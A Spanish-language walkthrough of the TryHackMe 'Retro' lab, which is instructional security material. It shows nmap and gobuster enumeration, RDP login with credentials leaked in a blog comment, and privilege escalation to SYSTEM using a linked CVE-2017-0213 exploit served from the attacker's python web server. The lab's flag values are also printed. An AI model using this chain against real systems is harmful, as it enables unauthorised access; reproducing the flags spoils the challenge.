---
layout: writeup
title: Retro - TryHackMe
excerpt: "Para resolver Retro se realizó una enumeración web sobre el servidor IIS que permitió obtener credenciales mediante Information Disclosure. Con acceso por RDP, se explotó una vulnerabilidad del kernel (CVE-2017-0213) para escalar privilegios a NT AUTHORITY\\SYSTEM."
date: 2026-04-02
classes: wide
header:
  teaser: /assets/images/thm-writeup-retro/retro_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Windows
  - IIS
  - RDP
  - Information Disclosure
  - CVE-2017-0213
---

![Logo Máquina Retro](/assets/images/thm-writeup-retro/retro_logo.png)

Para resolver Retro se realizó una enumeración web sobre el servidor IIS que permitió obtener credenciales mediante Information Disclosure. Con acceso por ***RDP***, se explotó una vulnerabilidad del kernel (`CVE-2017-0213`) para escalar privilegios a `NT AUTHORITY\SYSTEM`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-retro/scanPorts.png)

Como podemos ver, nos ha reportado dos puertos abiertos, tanto el puerto 80 corriendo ***"Microsoft IIS httpd 10.0"*** como el puerto 3389 corriendo ***RDP*** (Remote Desktop Protocol).

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más. 

Primero, el puerto 3389 RDP es un protocolo que nos permite acceder mediante una interfaz gráfica al equipo víctima, pero no podemos acceder ya que necesitamos credenciales válidas.

Luego está en el puerto 80 corriendo un servidor http IIS de Microsoft, esta es la ruta más directa para comprometer el equipo. Para ello, accedemos al servidor mediante el navegador.

```
http://<IP victima>/
```

![Acceso servidor Microsoft IIS](/assets/images/thm-writeup-retro/accesoServerIIS.png)

Al acceder a dicha url, podemos ver correctamente el servidor Microsoft IIS. Ya que no hay una vía de ataque evidente, vamos a hacer descubrimientos de directorios en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -t 100 -r
```

![Enumerar Gobuster servidor IIS](/assets/images/thm-writeup-retro/gobusterServerIIS.png)

Nos ha reportado dos directorios accesibles; ***retro*** y ***Retro***. Al acceder al directorio `/retro`, vemos un portal de videojuegos retro donde puedes hacer posts de tus videojuegos favoritos.

```
http://<IP victima>/retro/
```

![Directorio Retro Servidor IIS](/assets/images/thm-writeup-retro/directorioRetroIIS.png)

Investigando en el portal, podemos ver un usuario llamado ***Wade*** que ha estado posteando varios articulos.

![Username Wade](/assets/images/thm-writeup-retro/usernameWade.png)

Si accedemos a su perfil, podemos ver todos los posts que ha subido.

```
http://<IP victima>/retro/index.php/author/wade/
```

![Posts Wade](/assets/images/thm-writeup-retro/postsWade.png)

Revisando todos los posts de ***Wade***, lo único que se puede destacar es, al acceder al post `Ready Player One`, podemos ver un comentario del propio usuario diciendo `"Dejando una nota en caso de que se me olvide como se deletrea: parzival"`.

![Password Wade](/assets/images/thm-writeup-retro/passwordWade.png)

## Explotación

Al tener estos datos del usuario ***Wade***, probamos las credenciales obtenidas para acceder al equipo mediante el protocolo RDP del puerto 3389: `wade:parzival`.

```bash
sudo xfreerdp /u:wade /p:parzival /v:<IP victima>
```

![Acceso RDP](/assets/images/thm-writeup-retro/accesoRDP.png)

Como podemos ver, hemos accedido correctamente al equipo víctima, con el usuario ***Wade***, mediante las credenciales obtenidas en la enumeración del servidor web IIS.

En el directorio `Desktop`, podemos visualizar la flag del usuario en el archivo `user.txt`.

```
3b99fbdc6d430bfb51c72c651a261927
```

![Flag Usuario](/assets/images/thm-writeup-retro/flagUsuario.png)

## Post-explotación

Ahora que tenemos acceso al equipo víctima, solo debemos de elevar nuestros privilegios al usuario `NT AUTHORITY\SYSTEM`, ya que el usuario ***Wade*** no tiene permisos de Administrador.

Analizando la máquina, podemos ver que se ha intentado acceder por la vulnerabilidad `CVE-2019-1388`, aprovechando el binario ***hhupd.exe***: `"vulnerabilidad de bypass de UAC que permite ejecutar código con privilegios elevados mediante la interacción con certificados"`. Pero esta vía de ataque resulta ser bastante poco efectiva, ya que esta máquina no funciona correctamente y no nos permite abrir dicho certificado con el navegador ***Internet Explorer***, por lo que se descarta esta vía de ataque.

![CVE HHUDP](/assets/images/thm-writeup-retro/cveHHUDP.png)

Investigando el sistema, identificamos una vulnerabilidad en el kernel de ***Windows Server 2016 versión 1607*** (`CVE-2017-0213`). Esta vulnerabilidad permite la elevación de privilegios mediante la ejecución de un binario especialmente diseñado, lo que nos permite escalar privilegios hasta `NT AUTHORITY\SYSTEM`.

Existe un exploit para explotar dicha vulnerabilidad en GitHub. Nos descargamos el comprimido llamado `CVE-2017-0213_x64.zip`.

```
https://github.com/SecWiki/windows-kernel-exploits/tree/master/CVE-2017-0213
```

![GitHub CVE](/assets/images/thm-writeup-retro/githubCVE.png)

Descomprimimos dicho archivo para obtener el exploit `CVE-2017-0213_x64.exe`.

```bash
unzip CVE-2017-0213_x64.zip
```

![Ejecutable CVE](/assets/images/thm-writeup-retro/ejecutableCVE.png)

Luego, solo nos faltaría descargar dicho exploit en la máquina víctima. Para ello, ejecutamos un servidor web mediante `python3` para compartirlo (importante ejecutarlo en el mismo directorio donde está almacenado el exploit).

```bash
python3 -m http.server 80
```

![Python3 Web](/assets/images/thm-writeup-retro/python3Web.png)

En la máquina víctima, abrimos el navegador e introducimos la ip de nuestra máquina atacante. Nos descargamos dicho exploit y se nos almacenará en la carpeta `Downloads\`.

```
http://<IP atacante>
```

![Descarga Exploit](/assets/images/thm-writeup-retro/descargaExploit.png)

Una vez descargado, ejecutamos dicho exploit y se nos abrirá la shell con permisos de `NT AUTHORITY\SYSTEM`, es decir, somos Administradores.

![Ejecutar Exploit](/assets/images/thm-writeup-retro/ejecutarExploit.png)

![Cmd](/assets/images/thm-writeup-retro/cmd.png)

Por último, podemos acceder a la flag de Administrador dentro del directorio `Desktop\root.txt`.

```
7958b569565d7bd88d10c6f22d1c4063
```

![Flag Root](/assets/images/thm-writeup-retro/flagRoot.png)

## Conclusión

En esta máquina se realizó una enumeración sobre un servidor IIS que permitió identificar información sensible en un portal web, obteniendo credenciales válidas mediante `Information Disclosure`. Con estas credenciales se accedió al sistema por ***RDP***. Finalmente, se identificó una vulnerabilidad en el kernel (`CVE-2017-0213`) que permitió escalar privilegios hasta `NT AUTHORITY\SYSTEM`, comprometiendo completamente la máquina.